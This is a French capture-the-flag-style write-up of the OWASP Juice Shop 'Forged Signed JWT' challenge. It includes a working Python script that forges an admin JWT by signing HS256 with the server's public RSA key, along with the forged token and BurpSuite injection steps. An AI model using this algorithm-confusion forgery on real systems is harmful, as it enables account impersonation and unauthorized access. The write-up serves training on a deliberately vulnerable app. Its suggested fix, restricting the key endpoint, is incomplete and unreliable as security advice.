# Forged Signed JWT

## 1) Méthodologie :

### Etapes suivies :

1- Avec un peu d'énumération et de logique on trouve un endpoint
```txt
/encryptionkeys
```
On y trouve notamment une clé jwt.pub que l'on va télécharger.

![encryption folder](images/forged_signed_jwt_encryptionskeys.png)

2- On obtient la clé suivante à l'intérieur:
```txt
-----BEGIN RSA PUBLIC KEY-----
MIGJAoGBAM3CosR73CBNcJsLv5E90NsFt6qN1uziQ484gbOoule8leXHFbyIzPQRozgEpSpiwhr6d2/c0CfZHEJ3m5tV0klxfjfM7oqjRMURnH/rmBjcETQ7qzIISZQ/iptJ3p7Gi78X5ZMhLNtDkUFU9WaGdiEb+SnC39wjErmJSfmGb7i1AgMBAAE=
-----END RSA PUBLIC KEY-----
```

3- On va donc créer un simple script python qui va nous permettre de créer le token forger avec le compte "rsa_lord@juice-sh.op":
```python
import hmac
import hashlib
import base64
import json

def b64url_encode(data):
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

public_key = open('jwt.pub', 'rb').read()

header = {"typ": "JWT", "alg": "HS256"}
payload = {
    "status": "success",
    "data": {
        "id": 36,
        "username": "coupon",
        "email": "rsa_lord@juice-sh.op",
        "role": "admin"
    },
    "iat": 1772187849
}

header_enc = b64url_encode(json.dumps(header, separators=(',', ':')))
payload_enc = b64url_encode(json.dumps(payload, separators=(',', ':')))

signing_input = f"{header_enc}.{payload_enc}".encode()

signature = hmac.new(public_key, signing_input, hashlib.sha256).digest()
sig_enc = b64url_encode(signature)

token = f"{header_enc}.{payload_enc}.{sig_enc}"
print(token)
```

4- Cela va donc nous renvoyer le token comme suivant:
```txt
eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJzdGF0dXMiOiJzdWNjZXNzIiwiZGF0YSI6eyJpZCI6MzYsInVzZXJuYW1lIjoiY291cG9uIiwiZW1haWwiOiJyc2FfbG9yZEBqdWljZS1zaC5vcCIsInJvbGUiOiJhZG1pbiJ9LCJpYXQiOjE3NzIxODc4NDl9.UFLIfwMPgxonWrhaAfxFcC-knzh_ALqi9ceTmSwIJ8o
```

5- Maintenant que nous avons le token, où doit-on le mettre ?
Aller simplement sur la page de login.

![login page](images/login_page.png)

6- Ouvrez BurpSuite et rentrez un login connu comme "admin@juice-sh.op" et comme mot de passe "admin123". Nous allons intercepter les requêtes et obtenir cette requête GET:

![get request](images/forged_signed_jwt_get_request.png)

7- Ajoutez maintenant le token comme suivant:

![add token](images/forged_signed_jwt_add_token_request.png)

8- On envoie la requête en appuyant sur "Send" et on obtient la réponse suivante :

![validation response](images/forged_signed_jwt_validation_request.png)

9- Cela va ensuite nous afficher le challenge réussi dans la page du Juice Shop

### Tools used :

- BurpSuite, Python

## 2) Vulnerabilities :

### Name :

- Faille sur le token JWT

### Composants affectés :

- Système d'authentification JWT

### Criticité :

- Critique

## 3) Risques :

Cette vulnérabilité permet à un attaquant de compromettre entièrement le système d'authentification.

Les impacts possiblent incluent :

- Usurpation d'identité

- Accès non autorisé aux données

## 4) Actions :

- Rendre privée l'accès à l'endpoint /encryptionkeys pour ne pas accéder à la jwt.pub
